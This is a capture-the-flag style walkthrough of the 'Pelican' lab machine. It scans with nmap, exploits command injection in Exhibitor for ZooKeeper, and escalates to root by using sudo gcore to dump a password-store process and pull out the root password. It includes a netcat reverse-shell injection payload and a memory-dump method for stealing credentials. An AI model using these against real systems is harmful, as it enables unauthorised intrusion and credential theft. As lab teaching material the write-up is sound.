# Pelican

## Reconnaissance

We start with an Nmap scan to identify the open ports and services running on the target.

```bash
nmap -p 22,139,445,631,2181,2222,8080,8081,46295 -sC -sV 192.168.154.98
```

The scan reveals several interesting services:

| Port | Service | Version |
|---|---|---|
| 22 | SSH | OpenSSH 7.9p1 |
| 139, 445 | SMB | Samba 4.9.5 |
| 631 | IPP | CUPS 2.2.10 |
| 2181 | ZooKeeper | 3.4.6 |
| 2222 | SSH | OpenSSH 7.9p1 |
| 8080 | HTTP | Jetty |
| 8081 | HTTP | nginx 1.14.2 |
| 46295 | Java RMI | — |

The SMB scripts identify the host as **PELICAN**, running Samba on a Debian-based system.

The ZooKeeper service and the web services are particularly interesting, so we investigate them next.

## Web Enumeration

When we browse to the web service, we find an **Exhibitor for ZooKeeper** interface. Exhibitor is a web-based tool for managing ZooKeeper ensembles.

![Exhibitor for ZooKeeper](images/pelican1.png)

After researching the application, we identify a remote command execution vulnerability. The relevant public proof of concept is available on [Exploit-DB](https://www.exploit-db.com/exploits/48654).

## Gaining Initial Access

The vulnerability involves command injection through the `java.env` script used by the application.

By supplying a command that starts a Netcat connection back to our Kali machine, we can obtain a reverse shell.

```bash
$(/bin/nc -e /bin/sh <KALI-IP> <LISTENER-PORT> &)
```

Before triggering the vulnerable functionality, we start a listener on our Kali machine using **Penelope**.

Once the payload executes, we receive a connection from the target.

![Reverse shell received in Penelope](images/pelican2.png)

We have gained an initial foothold as the user **charles**.

## Privilege Escalation

Now that we have access to the machine, we check which commands the current user can execute with elevated privileges.

```bash
sudo -l
```

The output shows that `charles` can run `gcore` with `sudo`.

The `gcore` utility creates a core dump of a running process. This can expose sensitive information held in that process's memory, including credentials.

### Finding a Useful Process

We enumerate the running processes and look for one that may contain useful information.

```bash
ps aux
```

Among the running processes, we notice `/usr/bin/password-store`, with PID `490`.

Since this process may handle stored passwords, its memory is worth examining.

### Dumping the Process Memory

The general syntax for `gcore` is:

```bash
sudo gcore -a -o <OUTPUT-PREFIX> <PID>
```

We use it to create a core dump of the `password-store` process:

```bash
sudo gcore -a -o /usr/bin/password-store 490
```

This creates a dump file named `/usr/bin/password-store.490`.

We initially try to inspect it with `cat`, but most of the output is binary data and is not human-readable.

```bash
cat /usr/bin/password-store.490
```

Instead, we use `strings`, which extracts printable character sequences from a binary file.

```bash
strings /usr/bin/password-store.490
```

Reviewing the extracted strings reveals a password belonging to the root account.

![Recovered credential from the process dump](images/pelican3.png)

## Root Access

With the recovered password, we switch to the root account:

```bash
su - root
```

After entering the password, we successfully obtain a root shell and can retrieve the root flag.

![Root shell and flag](images/pelican4.png)

## Conclusion

Pelican demonstrates how an exposed application vulnerability can provide an initial foothold, and how an overly permissive `sudo` rule can lead to privilege escalation.

In this case, permission to run `gcore` allowed us to dump a sensitive process's memory and recover credentials that enabled access to the root account.
